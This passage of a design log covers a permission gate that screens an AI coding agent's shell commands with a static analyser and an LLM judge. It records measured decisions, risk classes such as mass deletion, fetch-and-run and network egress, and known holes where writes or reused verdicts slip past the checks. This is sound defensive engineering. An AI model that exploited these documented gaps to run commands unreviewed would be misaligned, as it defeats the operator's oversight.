keeps the full reason set (the trim is display-only); the `Always (paths)` /
`Allow dir` / `Trust:` affordances and `Explain` are untouched — they are what
makes later runs quiet, which is the whole point of the box. `/dspat` keeps
everything: its verdict pair is computed after the prompt is built, and the mode
exists to be reviewed.

**`forced delete (-f)` is off the keep list on the operator's call, and it is
NOT a no-op** — recorded so the display choice is never read as a claim about
`-f`: it removes 0444 files (git's pack objects) that plain `rm` declines, and
it silences a missing path so a typo'd `rm -rf` continues quietly under a
non-`set -e` script. It just does not change what the command is about.

**Tests**: `test/prompt-builder.test.ts` (10-reason fixture — full set with no
verdict, keep-set only under one, tier-2 body unchanged) and
`test/prompt-flow.test.ts` (the wiring: the builder's `underVerdict` argument is
`true` with a verdict on the fall-through, `false` on a bare stop). Suite 4838.

### D31. The read bar faces the judge's locations too (2026-11-28)

**The hole.** Every read the gate stops on comes from a location the *floor*
derived: `analyzeCommand` names a path, it is outside cwd/allow-list, the
gate stops. A read the floor never derived is invisible to that stop — the
judge sees it in stage 2 and says nothing binding, so the command runs with
no bar and no prompt. `judgeWriteOutside` (D19) already closed the same hole
on the write side; reads had no equivalent.

**The decision: strict only.** The judge's reported locations may ADD a stop;
they may never remove one. The allow direction was measured and rejected:

- the *reason* side of the decision log (`.log/decisions.jsonl`) puts the
  whole ceiling of a "judge may allow" feed at **6 of 102 bash prompts**
  (`unresolved $f`, `unresolved $mk`, `unresolved $C`, one `mk=$(rg …)` form):
  unresolved tokens stop at the gate *before* the judge is consulted, so a
  judge-driven allow can only ever rescue that one class — and each of its
  rows still describes a command whose location the floor could not name;
- the judge's measured failure mode is **over**-attribution (below), which in
  the allow direction is a false ALLOW on a command with no operational
  history. Strict fails *safe*: an over-attribution costs one extra prompt.

**Input = `floorMisses`, not the raw report.** `judgePathLogFields`
(`judge/paths.ts`) already subtracts two things before writing the ledger: a
path the stage-2 report echoes from the session context (`contextMisses` —
18 of 53 `kind:"paths"` rows at 4.8.0 contain one, so the echo is the single
most common false location) and an invented join onto a known dir. Consuming
`floorMisses` keeps enforcement and the ledger describing the same set. It is
also why this never goes through a `MissFact`: a miss is precisely what
`tryIntentOverMiss` lets a verdict clear, and a stop the judge produced must
not be its own witness.

**Two drops.** `/[<>]/` templates (`/proc/<pid>/status`) and root-or-empty
names. Both survive `sanitizeDirs` (which only rejects a leading `<`), and
neither can ever be admitted by a grant — a stop with no way out is a bug, not
a safety property.

**Measured on the 4.8.0 ledger** (`.log/judge.jsonl`, the 77 rows present
before this change: 53 `kind:"paths"` rows, 225 reported paths, replayed
through `makeManualBar(createStore(), row.cwd)`): 26 `floorMisses` entries in
12 rows (19 distinct location strings) → **7 would stop / 19 already in-bar**,
from **4 distinct locations**, each named by a real operand:
`~/.venv/bin/python`, `/mnt/Ndr/node_modules/.bin/vitest` (both the
argv0/install-tree class queue item 10 handles properly),
`/mnt/Ndr/ab/pj3-pre.json` (an env-var value), and
`/mnt/Fast/Pi/agent-ext-snapshots-repo.git` ×4 (a bare `git --git-dir=`).
136 of the 225 reported paths still exist on disk; the rest are `/tmp` scratch
the session deleted, `/proc/<pid>` templates, and one dead pid's `/proc` dir —
artifacts of time passing, not invented locations. (Command-text traceability
cannot be measured this way: 44 of the 53 rows are `cmdCut` truncations, so
only 61/225 report strings still appear literally in the logged command.)
The cost of the asymmetry is therefore **7 extra prompts across 53 judged
commands**, and the
known false-positive shape is a path named in the command text but never
opened (a comment or a string literal) — `namedInCommand` keeps it a floor
miss in 3.49.0, so it becomes a stop. Fails safe: one prompt.

**Wiring.** `judgeReadOutside(pd, store, report, ctx)` (`gate/dspa-gate.ts`)
→ `readOutsideStop` in `tryDspaAutoAllow` (`gate/fallthrough.ts`), inside the
`approve && low|medium` block *after* `writeOutsideStop`, so the write bar wins
when both fire; the stop is `advisory: true, stopClass: "outside-base"`,
reason `outside base (judge: <dirs>)`, and it carries `readOutside` on the
`DspaGateResult` next to `writeOutside`. `ui/prompt-flow.ts` injects those
dirs into the prompt's read tier, and the retry path re-computes the same
function on its fresh stage-2 report so a re-run cannot auto-allow past a
location the first pass would have stopped on.

**Dead end fixed on the way (D19 / D-h).** A judge-reported write the
*analysis* never flagged reached the prompt with `outsideWriteDirs` set but
`needsWriteApproval` false — no `Allow writes` tier, ungrantable every run.
`grantDecision` now sets both flags for both classes.

**One accepted limit.** The retry re-renders the prompt *body* only, so a
dir newly named there cannot be granted in place. The next identical run stops
in the gate pass, where the grant tier does render; that is the path the
operator ends up on, and the reason the retry's `allows` requires
`readOutside.length === 0` rather than trying to be clever.

### D32. One session verdict per script payload (2026-11-28)

**The hole (two halves).** T3 sends every script-bearing command straight to
stage 2, and stage 2 is uncached by construction — so the same script text was
sent, re-read and re-verdicted on *every* run of the same command. And the
payload reader returned only the FIRST script a command executes:
`python3 a.py && python3 b.py` judged a.py while b.py ran unjudged. The floor
cannot cover the second half either way — it does not mine a file script's body
for paths (a body writing `/etc/passwd` analyses `writePaths: []`, measured on
a fixture), and in manual mode that same command resolved to `undefined`: a
plain allow, no prompt, no judgment at all.

**Priced first (`.log/decisions.jsonl`, 1731 bash rows, 2026-11-28).** 140 of
those rows execute an untrusted local script; **144 script runs over 52
distinct paths**. Dropping the session's own scratch (`test/zz-*`, `/tmp/*`):
**18 distinct scripts, 80 runs** — 62 re-sends, **3 881 137 B ≈ 3.7 MB** of
script text sent again to re-litigate a verdict the session had already made
(payload bytes only; the packet around each ride costs more on top). The
distribution is the point: `tools/build_drive_splits.py` **41×** @66 KB, a test
file **8×** @81 KB, `skills/doc-search/scripts/q.sh` **4×** @33 KB, a
**122 KB** `app.js` **3×** — a handful of files, most of their passes
identical. The multi-script half costs essentially nothing here (**2 rows in
the whole ledger name two scripts, 0 in the last 260**): it is a correctness
fix, not a token fix, and it is cheap for exactly the same reason.

**The decision: reuse the verdict, session-scoped, with no new UI.** The first
run of a new or edited script is read and judged as before; a later run of the
SAME evidence in the same session reuses that verdict with **no model call**.

- **The key is the model plus the whole judgment input** (`scriptVerdictKey`
  delegates to `judgmentCacheKey`, `judge/judge.ts`) — command, cwd, segments,
  risk reasons, affected paths and the scripts' content. So the busts are
  automatic and need no invalidation code: an edit to the script, a different
  argument, a different cwd, a new risk reason, or a different judge model each
  start a fresh verdict. The reuse rule is readable from the ledger without
  the packet: a re-run shows the same `sha` per path, an edit shows a new sha
  on the same path.
- **Every outcome is reusable, not just approve.** A DENY re-shows the same
  prompt with the same verdict line at no cost; a DEFER likewise. The operator
  stays the decider either way — reuse never auto-allows by itself.
- **Session-only** (in-memory, LRU 24). Restart forgets. Disk was considered
  and rejected: a persisted script verdict is an approval that outlives the
  session, the task and the operator's memory of it, with no UI to review it.
- **No grant tier, no button.** There is nothing to grant: the class converts a
  manual auto-allow into a judged prompt internally, so it rarely shows one,
  and a trust button here would ask the operator to decide a question they
  already decided by running the command once.
- **Only the MODEL CALL is reused.** The D19 write bar, the D31 read feed,
  `hasFileScriptOutsideCwd`, `logJudgePaths`, the ledger lines, the counters and
  the widget all still run on a reused pass — enforcement re-runs every time,
  on the verdict the first pass produced. That is also why no `JudgeStageOutcome`
  shape changed.
- **`Judge again` forces a fresh call** (`JudgePromptDeps.forceFresh`): the
  option exists to draw a new sample, and a cached answer would make it a
  silent no-op. /dspat and manual Explain are out of scope for the same honesty
  reason — both present a reading the operator asked for, and an old verdict
  must not be painted as a fresh one.
- **A separate Map from `judge.ts`'s LRU**, deliberately: stage 1 and stage 2
  share one `pairDeps.input`, and that cache's key names neither the stage nor
  the system prompt — putting stage-2 verdicts in it would hand stage 2 a
  stage-1 verdict for the same operation. Pinned by a test.

**The accepted trade.** The key covers everything *evidence-shaped*; what it
cannot cover is stage 2's one extra input, the `## Session context` section, so
it is out of the key: a script approved early in a task auto-allows later in a
different task of the same session. Accepted because the alternative is no
reuse at all (the session context almost always differs between tasks), and
because what protects the later run is unchanged: the floor's own stops, the D19
write bar and the D31 read feed all still fire on the reused verdict.

**Honesty.** `judgeVerdictBlock` prints `(low, s2 cached)`: an operator deciding
from that line must be able to tell a re-read from a judgment. The always-on
judge ledger gets one `kind:"script"` line per stage-2 script pass — fresh call
and reuse alike, one flag apart (`reused`), with each payload's path, content
sha and size — so the win is readable from the ledger rather than inferred from
missing rows. Stage 1 does not log one (it has no reuse question to answer).

**Wiring.** `findExecutedScripts(analysis, cwd): ExecutedScript[]`
(`analysis/script-payload.ts`, every segment, deduped by path, replacing the
first-match reader — no shim) → `JudgmentBashInput.scripts?: JudgmentScript[]`
(`judge/packet.ts`), rendered as one fenced section each, sharing the one
payload budget, so **the second script is what gets withheld when they do not
all fit, never the one the judge would have read first**; headings
`## Script 1/2: … (untrusted)` (plain `## Script:` when there is one).
`judge/script-verdicts.ts` holds the cache; `runJudgeStage` asks it after
building the input and returns before the widget and `judge()` on a hit.
`logJudgeScript` (`gate/decision-log.ts`) writes the ledger line where the
decision is made. `resetScriptVerdictCache()` runs on `session_shutdown` next to
`resetJudgeCache()`. Tests: 75 files / **4888** (was 74 / 4856 at 4.9.0) —
identification (both scripts, per-segment cwd, dedupe), the packet (numbered
sections, budget order), the cache (bust per evidence change, incomplete
verdicts never stored, LRU eviction and refresh), and the wiring (reuse under
/dspa only, `forceFresh`, bars-on-a-hit, the `cached` line, the ledger rows).

### D33. A body's write marker mints the places its write calls name, not every path it mentions (2026-11-28)

**Defect.** `codeBodiesWrite` answers one question per body — *does this program
write anywhere?* — and until now its `true` pushed **every** path literal the body
extractor threaded out onto the write bar. A script that writes one scratch file
and merely *mentions* an install directory was therefore stopped as a write to
that directory, and the prompt's grant offer named a place the command never
touched. Measured 2026-11-28: a `python3 - <<PY` that staged a tree into `/tmp`
offered a `Write` grant for `~/.pi/agent/extensions`.

**Rule** (`analysis/body-roles.ts`, per **occurrence**, deliberately lopsided — a
path leaves the write bar only when the body positively *reads* it):

- **READ** — a call that cannot create, truncate, move or delete
  (`config/bash-patterns.ts` `BODY_READ_CALLS`), `open(p)` with no write mode
  (`r+`/`w`/`a`/`x` and an unreadable mode argument stay writes), or the **source**
  argument of a `copy*`. `rename`/`move`/`replace`/`rmtree` mint **both** ends.
- **FLOW** — pure path algebra (`join`/`expanduser`/`abspath`/…): touches nothing,
  so the verdict moves outward to the variable the result is assigned to, or to
  the next enclosing call.
- **WRITE** — everything else, including an unknown callee and a bare mention.
  Fail closed on purpose: a false prompt is cheaper than a missed write.

A variable carries its path's role (`dst = join(HOME, ".bashrc")` handed to
`open(dst, "w")` *is* a write of `HOME`), so `EXT = "<dir>"` used only by
`open(EXT + "/README.md")` is not one. `scanBody` skips role analysis for shell
verbs and for bodies `codeBodyOpaque` refuses to interpret.

**Where the walk stops, and what that costs.** It follows simple assignments and
calls, and stops at a value the analysis cannot model: a **function return**, a
**collection element** (a tuple, a `for x in (…)` iterable), a subscript target.
The operator chose that boundary over a dataflow engine, so the known holes are
real and stay open:

    def out(): return os.path.join(TMP, "x")
    open(out(), "w")            # TMP is never minted

The live command above sits exactly on a hole — `EXT` appears only inside
`os.path.join`, inside a `for p in (…)` tuple inside `def resolve()`, and the
result escapes via `return` before reaching `shutil.copy2(src, dst)` (a read).
Two stops, so no read-proof, so the write stands and the offer stays wide.
**That command is still supposed to prompt**: it genuinely writes `/tmp/macport`
and `/tmp/p.diff`, both outside base. D33 narrows the offer; it never un-stops a
command that writes where it writes.

**Measured before shipping** (frozen `.log/decisions.jsonl`, 1821 real bash rows,
HEAD vs D33, floor + gate, no model): gate outcomes moved **0**; write evidence
changed on **2 rows** — `python3 -c "json.load(open('<cfg>'))"` and
`open("/tmp/v.patch").read()`, both correctly demoted to reads. The base rate is
small because the floor mines few bodies: only **18 of 1821** rows mint any code
body write evidence at all (37 locations). D33 is correctness at the
false-grant-offer level, not a prompt-volume lever — and the ledger's own
`target` field cuts at 1000 chars (`targetCut`, **114** bash rows), so a replay
of long commands must recover their full text from the session transcript or it
measures a truncated body.

**Wiring.** `analyzeBodyRoles(text): BodyRoles` (`analysis/body-roles.ts`) is
built once per body; `roleAt(offset)` answers for the literal starting there, with
the verdict memoised on the *variable* it came from rather than the offset. It is
called from `bodyPaths` (`analysis/bash-parser.ts`), which now returns
`{read, other}` evidence instead of a flat list, and from the `codeBodiesWrite`
loop that pushes body locations onto the write bar, which drops the read-only
ones. Tests: 75 files / **4889** (was 75 / 4888 at 4.10.0).

### D34. A path-qualified program is barred where the shell was told to exec (2026-11-28)

**Defect.** G4 mints a path-qualified program word as a path operand, and it
located that operand with `resolvePathReal` — the **realpath**. Launchers are
symlinks in the normal case (`~/.local/bin`, `node_modules/.bin`, `.venv/bin`),
so the read bar tested the file behind the name instead of the name: the stop,
the evidence line and the `Always` grant all named a folder the command text
never carried. Measured on the frozen ledger, **199 of 2015** non-cut bash rows
(10%) asked for a grant that was not the directory the operator runs from — the
standing shape being `.venv/bin/python` → `/usr/bin`, an offer to read all of
`/usr/bin`, and the reported symptom `~/.local/bin/tsc` →
`~/.local/lib/node_modules/typescript/bin`. The grant did converge, at the
wrong unit: approving a payload tree because a launcher pointed into it.

**Rule.** A program word is located at the path **as the shell was told it** —
absolute, `..` folded, no symlink followed (`resolvePathLexical`) — at BOTH
mints: the parse-time G4 site (`bash-parser`) and the post-`cd` re-base
(`cwd-tracking.relativeWord`, keyed off the new `CwdDependentToken.isArgv0`
role). The hop is not dropped, only demoted to display: `realpathOfResolved`
(`resolvePathReal` minus its `path.resolve`) still computes the target for the
prompt's `symlink:` line, and `PathHop.writtenAt` carries the location the bar
actually tested, so that line survives the filter which drops hops the outside
set never reached. The judge feed gets hop targets as **floor knowledge**
(`judge/paths`): a report naming the file behind the link reports the SAME
binary, and `judgeReadOutside` reads that very field — without the amendment
every symlinked launcher would log a permanent `floorMiss` row and re-open the
D31 stop one grant deeper.

The direction is the one the identity rule already took: `buildSignature` names
a qualified program by its path **as written** (G4), so the read bar and the
signature now ask the same question of the same token. Nothing moved in the
exec gate — a path-qualified argv0 still never auto-allows on its basename.

**What it costs, both ways.** (a) Loosened: a program word INSIDE the base
whose link leaves the base is no longer a read-bar stop. Inside-base reads are
the working set by design, and anyone who can plant a link in the base can
plant the payload there, which was never stopped. (b) Tightened: the mirror
shape gains a stop — the written path is outside base while its target sits in
a config-read dir. The operator chose fail-closed over the old auto-allow.

**Measured before shipping** (frozen `.log/decisions.jsonl`, **2015** non-cut
bash rows, HEAD vs D34, floor + gate, no model): decide-kind moved **0**; gate
outcome moved **1** — `cd <worktree> && <worktree>/node_modules/.bin/vitest`,
which had auto-allowed because its realpath is inside the config-allowed
`~/.pi`; the stop now reads `outside-base (<that .bin/vitest>)` beside the hop
that says where it lands, and one `Read <that .bin>/*` clears it for good.
Stop *sentences* changed on **62** rows, evidence/grant lists on **199**,
**55** rows gained or changed a `symlink:` line.

**Wiring.** `resolvePathLexical` / `realpathOfResolved` (analysis/path-analysis.ts);
`mintArgWord(…, lexical)` + `recordExecHop` (analysis/bash-parser.ts);
`CwdDependentToken.isArgv0` (analysis/cwd-tracking.ts); the `writtenAt` clause in
the hop filter (analysis/command-analysis.ts); hop targets in the floor set
(judge/paths.ts). Tests: 75 files / **4899** (was 75 / 4894 at 4.12.0), and the
five new rows were each A/B'd — they fail on HEAD.

### D35. A shape-only floor stop beside a bounded rm is the judge's to release (2026-11-29)

**Defect.** The rm carve-out releases a bounded, explicit rm, and the branch then
re-stopped the whole command for any risk reason that survived the carve-out's own
exemptions (`RM_RISK_REASON_RE`, D-b's class-label exemption, the location and
wrapper families). The filter keys on the reason's **presence**, not on what it
claims, so a SHAPE the judge rules on by default — an interpreter running, a `tar`,
a `ln` — held the command for the human. Frozen ledger: **16** such prompts in 2152
bash rows, and each one had already paid the full judge pair before the human was
asked, because D16 makes a floor stop advisory (stage 1 AND stage 2 run). The
interrupt was a second question about a command whose verdict was already in hand.

**Rule.** `analysis/risk-classes.ts` names every surviving reason. When all of them
are **released shapes** — script execution, archive operations, remote file
transfer, link creation, process termination, the five classes this ledger measures
— the `dangerous` stop does not fire, and the cascade that was already running
decides: stage 1 `approve`+low auto-allows, while `deny`, `defer` and a failed call
still reach the operator, whose prompt is then the judge's own decline with no floor
stop attached to it.

Never a shape, each named in the table so an audit sees *considered and kept*
rather than *never looked at*: **mass deletion** in every form — the evaluator's
counts, `entire tree|home deleted`, `aws s3 rm --recursive (bulk deletion)` — the
operator's exclusion, blast radius staying a human call; `[…Absolute]` bars; the
git forms that discard pre-existing work (my conservative call, kept despite two
ledger rows: the judge has no copy of what was thrown away); a git command pointed
outside the working set, which is a location; fetch-and-run and package managers;
remote teardown; device, power, privilege; arbitrary code; in-place editors and
per-file walkers. The filter runs LAST in the branch — delete-scale, the rm-target
rules, the path, write and credential bars, the absolute bars and egress all had
their turn first and passed — and the release is narrower than the reason text:
`rm -rf ./out && rsync -a src/ host:dst/` still stops, as `network-egress`.

The table is a fail-**closed** allowlist keyed on reason TEXT, the same coupling the
carve-out's exemption regexes already use: a reason string is a risk flag's only
identity once analysis leaves the evaluator. A reason this file never heard of is
not a shape and keeps its stop.

**Measured before shipping** (frozen `.log/decisions.jsonl`, **2152** bash rows,
HEAD vs D35, floor + gate, no model): rows newly passing the gate **5**, new stops
**0**, and the `dangerous` class **16 → 5**. Six of the 16 fell through the filter
onto the more precise bar the shape reason had been naming first — 2 →
`outside-base`, 2 → `write-outside-base`, 2 → `untrusted-package` — so those
prompts now offer a grant instead of a bare danger flag; every other class count is
unchanged (they are the 388→390 and friends). Judge cost goes down, never up: a
floor stop pays two model calls (D16), a released row pays one when stage 1
approves low.

**Wiring.** `analysis/risk-classes.ts` (new — `classifyShape` / `judgeReleasableShape`
/ `releasableShapeClass`, one ordered table, and a `stripTags` that never strips an
`[Absolute]` tag); `gate/dspa-gate.ts` filters `otherDanger` through it, so the stop
sentence names only the blocking reasons. Tests: `test/risk-classes.test.ts` (the
released five, mass-delete and non-shape rows, the fail-closed case, and a coverage
case that drives the real evaluators over a 50-command corpus and asserts every
reason they emit is a table entry — that is where a new evaluator reason surfaces,
since at the gate it fails silently) plus 6 gate rows and 2 `/dspa` integration
rows, one of which is the judge-decline path. Suite **76 files / 4913** (was 75 /
4899 at 4.12.0), and every new row was A/B'd — they fail on HEAD.

### D36. Every advisory floor stop pays the blocking judge call (2026-11-29)

**What this amends.** D28's `ADVISORY_JUDGED_STOPS` is deleted. The condition
in `gate/fallthrough.ts` is now `gateResult.advisory` alone, which is the
invariant the gate has always honoured: every stop site in `gate/dspa-gate.ts`
sets `advisory: true` (verified by reading every `ok: false` return — the only
one without it is the type declaration). `judgeSkipped: "not-run"` therefore
survives only as the defensive branch for a stop that opts out of advice, plus
the manual regime, which never reaches this cascade.

**Trigger (the operator, same day).** A doc-extract A/B loop —
`for i in 1 2 3; do rm -rf out-new$i work-new$i; …; done` — stopped with
`delete target not static (out-new$i)` and six `unresolved:` rows, no verdict,
and the operator's objection was the rule, not the case: *any floor stop should
be advised by the judge; pressing `Explain` to get the advice that already
exists should never be the flow.*

**Why D28's exclusion failed here.** D28 kept a class bare when its own reason
already named the location. A `delete-scale` reason states the opposite: the
floor could not name the target, which is the whole question a delete prompt
must answer. The `for x in 1 2 3` in-list makes the reach trivially derivable
from the command text, and stage 1 reads the command text — so the one call
that could answer was the one D28 skipped. This is D28's own reversal mechanism
(`outside-base`, one day earlier) applied to the rest of the set.

**The cost argument had already lapsed.** D28 priced the call at ~0.6k fixed
tokens plus a local round trip. But a stop carrying unresolved tokens
ALREADY pays an LLM call before the prompt renders: `judge/path-resolver.ts`,
awaited at `ui/prompt-flow.ts:114`. Those five prompts spent a call, printed
its answer as a `→ LLM: /tmp/dxrace/out-new1 …` path list, and still rendered
no verdict — the expensive half was in the bill, the useful half was not on
screen.

**Measured.** `.log/decisions.jsonl`, 2026-11-29: 5 `delete-scale` floor
stops, every one `judgeVerdict: none` / `judgeSkipped: not-run`; 4 of the 5 a
loop over a literal in-list (`$i`, `$tag`) whose targets the resolver went on
to name in the same prompt. D28's own 96-stop sample still shows the verdict
never *changed* these outcomes — that was never the question the operator was
asking the prompt.

**Decisions taken (grill, 2026-11-29).**
- **D22 unchanged**: stage 1 runs, stage 2 only when stage 1 withholds, with
  `CONTEXT_ALWAYS_STOPS` (`untrusted-package`) still exempt. No second call on
  the common path.
- **Blocking, not fill-in-later**: the prompt renders once the verdict is in,
  as every judged stop does today. (Operator: pi's prompt UI cannot be updated
  in place anyway, so async advice would be a new mechanism for a worse read.)
- **No opt-out list any more.** The `advisory?: boolean` field on
  `DspaGateResult` is the single lever, which is what it was added for; a
  future bare stop declares itself bare at its own site instead of joining a
  module-level roster.

**Ledger reading after this change**: `judgeSkipped: "not-run"` on a dspa stop
means someone added an `advisory: false` stop site — it is no longer evidence
of a scope class. `d22` and `floor-before-verdict` carry the shape stops now.

**Wiring.** `gate/fallthrough.ts` (the condition, the two cascade comments);
`test/dspa.test.ts` (the membership-pin test is replaced by two behaviour
rows: `rm -rf $D` → `delete-scale` pays stage 1, skips stage 2 on approve,
logs `d22`; `find / -name tty.js` → `full-fs-scan` pays both, since its stage 1
denied; the `CONTEXT_ALWAYS_STOPS` pin stays on its own).

## 4. Phasing

- **Phase 1 — done**: rm-branch non-rm-dangerous filter (`4957afc`); dspa
  stop-tag in the decision log (`2f0da9c`). Suite 3210.
- **Phase 2 — done** (2026-08-23): D1 gate split (`0ac786e`), D2 stage 2
  (`3ee25e8`), D6 log kind (`360bac4`). The original 17 doc-extract python
  lines were lost when the pre-reload log was deleted; the fixture is a
  representative reconstruction (test/dspa-gate.test.ts, "doc-extract
class"). Suite 3229.
- **Phase 3a — done** (2026-08-24): D3 (dir-granted file writes judged —
  `judgeDirGrants` flag in decide/decideFile, the probe in `gate()`, floor
  exemption in `dspa-gate.ts`). Suite 3239.
- **Phase 3b**: D4 (denial flow + escalation counters), armed with
  stop-tag + deny-kind data. Tally after the 2026-08-24 log (220 lines):
  22 judge verdicts, 0 rejects.
- **Phase 3c — done** (2026-08-24): D7 (resolve-then-gate for unbound paths
  in the floor: command-local var assignments + the `||`-ambiguous cd target
  resolve to the ordinary bar; unresolvable → judgeable). Suite 3258.
- **Phase 3d — done** (2026-08-24): D8 (floor shrink: package-manager run
  forms + non-recursive /tmp scratch rm are judgeable; fetch forms and
  recursive/var/glob rm stay on the floor). Suite 3263.
- **Phase 3e — done** (2026-08-24): D9 (dedicated `full filesystem scan
  (<cmd> /)` stop in the floor + analysis; the root is never an Always
  grant — bash dir tiers and file umbrellas stop before `/`). Suite 3272.
- **Phase 3f — done** (2026-08-24): D10 (trusted packages — fetchable run
  forms stop on `untrusted package (…)` with the judge's verdict shown
  advisory in the prompt; a `Trust: <pkg> (session)` option grants
  deterministic auto-allow for that package). Suite 3288.
- **Phase 3g — done** (2026-08-26): D11 (re-alignment — the floor's bar
  is the manual bar; the judge packet is untrimmed; the judge reviews
  all content-bearing manual auto-alls — file writes and granted script
  executions; advisory verdicts on scope-class floor stops; reverts
  `5ef1f0f` (a); log-inspect gains the resolution-mismatch audit check
  and `dspa --reasons`). Suite 3404.
- **Phase 3h — done** (2026-08-27): D12 (convergence — pinned-tail refs
  and multi-line literal args resolve at the parser (Tier 0); LLM path
  resolver with `→ LLM:` prompt lines; confirmed resolutions make the
  gate's sentinel pass deterministic; `pathGrantDirs` union grant;
  `.log/unresolved.jsonl`). Suite 3464.
- **Phase 3i — done** (2026-08-27): D13 (judge path report — the stage-2
  verdict carries an optional `paths` report; deterministic cross-check
  against the floor's own knowledge; `judgePaths` / `floorMisses`
  decision-log fields; `log-inspect.mjs dspa --paths` view). Suite 3486.
- **Phase 3j — done** (2026-08-31): D15 (parser resolutions — script-body
  paths join the path set; glob-tail assignment values bind to their
  directory; literal-path loop in-lists name every word). Suite 3444.
- **Phase 3k — done** (2026-09-10): D13 ledger semantics (the paths line
  is a floor↔judge disagreement that RAN THROUGH the floor — a floor stop
  writes no ledger line; the line carries BOTH sides — `floorPaths` +
  `judgePaths` + `floorMisses` — so the fault, the floor's blind spot vs
  judge reach, is the miner's call; the retry double-log is fixed — a
  stage-2 verdict that auto-allows via the retry hook was written to the
  ledger twice).
- **Phase 3l — done** (2026-09-12): D18 (write-mode base access — bare
  output redirects and opaque inline code under a re-based base face the
  manual WRITE bar; `write outside base (…)` stop with the `Allow writes:
  <dir> (session)` grant option; the packet carries the risk severity and
  the effective base's read/write grant state). Suite 3728.
- **Phase 3m — done** (2026-09-12): D19 (same-pass write bar — the
  stage-2 judge's `writes` report faces the manual WRITE bar in the SAME
  PASS as the auto-allow decision, first run included: the exact D18 stop
  + `Allow writes` option, no learned state, nothing persisted; a file
  script outside the working set escalates to the intent pass from run
  one, since only that pass reports paths). Suite 3750.
- **Phase 3n — done** (2026-09-13): D20 (base access for mixed segments —
  a path-like bare arg (contains `/`) under a tracked outside base forces
  the base flag even alongside resolvable targets; pre-D20 the early
  return at the first resolvable target suppressed `sawBareArg` in every
  mixed segment. Found by the D17 ledger: a kind-`paths` line where the
  judge reported a cd base the floor never saw. No-slash bare args keep
  the old rule; the D13 known set is unchanged — residual cd-target lines
  keep accruing as mining data). Suite 3767.
- **Phase 3o — done** (2026-09-13): D21 (grant state out of the judge's
  input — `effective base: <dir>` carries no `read: …, write: …` flags,
  and affected scope is a deny reason only when unreasonable/unsafe;
  D18 class 3 — write-verb stages with bare targets under a re-based base
  face the WRITE bar; the read-bar stop now carries `writeOutside`, so
  the read and write grant options land in ONE prompt). Suite 3784.
- **Phase 3p — done** (2026-10-03): D22 (floor stops stay advisory — the
  judge's verdict renders in the prompt as before D16; stage 2 is skipped
  when stage 1 approved, cutting the second sequential call on the common
  floor-stop shape; supersedes the same-day reverted bare-stop change
  `e315cc8`). Suite 3828.
- **Phase 3q — done** (2026-10-04): D23 (judge hygiene, mined from the first
  week of `judge.jsonl`: 7 lines — 4 infra, 3 paths, 0 diff). Five changes,
  all on the judge's own defects, none on the floor:
  (a) the system prompt now opens with the tool-call requirement (it is the
  only tool, a text-only reply is a failed judgment) and states there is no
  channel to the operator — a thin packet is a `defer` with reason "missing
  information", not a question back (3 of 4 infra lines were prose replies,
  1 was a `{"question":…,"options":[…]}` verdict); a question-shaped reply is
  additionally labelled `bad-args: asked-user: …` so the defect is countable.
  Prose stays a fail-safe defer — no packet-text parsing, no retry.
  (b) stage 2 is told that paths named in the Session context section are not
  paths of this operation, and such a miss is now logged as `contextMisses`
  instead of inflating `floorMisses` (kept, never suppressed — the bleed rate
  is what makes the prompt fix measurable).
  (c) `isCovered` counts an ANCESTOR of a known floor path as covered: the
  judge naming `…/extensions/memory` for a command whose floor saw
  `…/memory/SKILL.md` is the same location generalized upward, not a place the
  gate never saw. The old glob-only rule stands where it matters — the write
  bar (`judgeWriteOutside`) sees the sanitized `writes` list directly, so a
  broader WRITE claim still escalates.
  (d) the ledger's `error` field is judge()'s own typed `failReason`
  (model-unresolved / auth-failed / timeout / no-tool-call / bad-args /
  call-failed); `no-explanation` is gone — it labelled every failure the same
  and pushed the real class into `detail`.
  (e) `sessionContextPaths()` (session-context.ts) exposes the paths the
  digest names, so (b) is decidable without re-reading the packet text.
  (f) the explanation is compact: the prompt asks for ONE plain sentence (no
  command echo, no code, <160 chars), `EXPLANATION_MAX_CHARS` 440 → 240, and
  the cut keeps the first complete sentence instead of slicing mid-word.
  Suite 3866.

## 5. Open questions (grill order)

1. **Q1 — RE-CONFIRMED 2026-08-26 (D11): outside the *manual* bar stays on
   the hard floor.** "Outside base" = outside what manual mode auto-allows
   (cwd + grants + config-allowed + trusted scripts). Scope grants are a
   user-only decision (Always-for-dir); the judge judges content inside
   granted scope — including manual-bar locations — and can never grant
   scope itself. An outside-base stop still prompts with the manual
   Always options, so the user can grant the scope.
   **REVERSED IN PART 2026-10-20 (3.40.0, `docs/dspa-intent-floor.md`
   D-g):** the judge still cannot grant scope — no verdict clears a write
   outside the write bar, and the Always tiers are unchanged. What moved is
   that "outside the bar" was read as covering *locations the parse cannot
   name*: those are miss stops now, judged for what they touch, and an
   out-of-bar READ can auto-allow on a guarded intent clear.
2. **Q2 — RESOLVED: network egress stays on the hard floor for phase 1.**
   Intent doesn't de-risk a URL; the future opening is a trusted-domains
   setting (halter's `autoMode.environment`), revisit with stop-tag data.
3. **Q3 — RESOLVED as specified**: 4 user messages / 3000 chars + 10-line
   tool digest (≤120 chars/line) + grants list (≤10 lines), reasoning-blind.
   Source: `ctx.sessionManager.getEntries()`. Timeout bump only if measured.
4. **Q4 — RESOLVED**: stage 1 approve+low only; stage 2 approve+{low,
   medium}; high/reject never auto-allow. Escalation thresholds → Q5.
5. **Q5 — RESOLVED**: deny → agent with the good-faith instruction; 3
   consecutive → user prompt; 20 total → session degrade. Reset on success,
   global counters.
6. **Q6 — RESOLVED**: defer → user prompt; defers never touch the 3/20
   counters.
7. **Q7 — RESOLVED**: file writes get the full two-stage flow, same
   verdict policy as bash.
8. **Q8 — RESOLVED**: stage 2 uncached (its context hash includes the
   just-blocked op → can never hit); LRU stays stage 1 only.
9. **Q9 — RESOLVED**: new kind `deny`, reason `dspa: judge denied (stage
   N)`, no model text.
10. **Q10 — RESOLVED**: keep the proposed phasing. Phase 2 = D1+D2+D6
    (widening; rejects still prompt). Phase 3 = D3+D4 (the silent denial
    flow + dir-granted file writes), armed with stop-tag + deny-kind data —
    D4 changes what the user *doesn't see*, so it goes live last, with
    numbers.

## 6. Round-6 audit grill — resolved decisions (2026-10-17)

**Status: DECIDED.** G1, G2, G5 and G6 are BUILT (3.38.0 — `85beef0`, `181e7eb`,
`a0f7a2d`, `2b6494b`, `6fb30b1`); G3 and G4 are BUILT (3.39.0 — `81975bb`,
`38b8a2d`), G7 too (`7a36c07`, same release); G8–G11 and G13 are not built. Resolved by grilling the 2026-10-17
handoff
